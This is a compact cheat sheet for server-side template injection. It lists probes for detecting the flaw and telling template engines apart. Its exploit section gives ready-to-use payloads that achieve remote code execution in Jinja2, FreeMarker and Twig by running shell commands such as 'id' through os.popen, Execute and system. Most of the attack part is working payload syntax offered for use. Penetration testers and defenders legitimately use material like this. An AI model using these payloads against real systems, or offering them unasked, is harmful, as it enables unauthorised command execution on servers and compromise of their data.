# Server-Side Template Injection (SSTI) + Expression Language

## Detect
- Inject a math probe and see if it EVALUATES (result appears without the raw expression):
  - `{{7*7}}` -> 49 (Jinja2/Twig), `${7*7}` -> 49 (FreeMarker/Thymeleaf/JSP-EL), `#{7*7}` (Ruby/JSF), `<%= 7*7 %>` (ERB), `%{7*7}` (OGNL/Struts), `@(7*7)` (Razor), `${{7*7}}` (Handlebars/Smarty).
  - Use a distinctive product like `1337*7331`=`9801547` so a coincidental `49` on the page doesn't false-positive; require the raw expression NOT to appear (else it's just reflection, i.e. XSS).
- Anywhere user input hits a template: names, email subjects, error pages, "hello {name}".

## Identify the engine
- `${7*7}` works but `{{7*7}}` doesn't -> FreeMarker/EL. `{{7*7}}` works -> Jinja2/Twig. Confirm with engine-specific syntax (`{{7*'7'}}` -> `7777777` in Jinja, error in Twig).

## Exploit -> RCE
- Jinja2 (Python): `{{ ''.__class__.__mro__[1].__subclasses__() }}` find `subprocess.Popen`, then `{{ cycler.__init__.__globals__.os.popen('id').read() }}` or `{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}`.
- FreeMarker (Java): `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
- Twig (PHP): `{{['id']|filter('system')}}` or `{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}`.
- Velocity/OGNL/Ruby ERB have their own RCE gadgets — start from the confirmed engine.

## Verify
- Execute `id`/`whoami` and return the output (`uid=`), or read a file. That is proof of RCE.
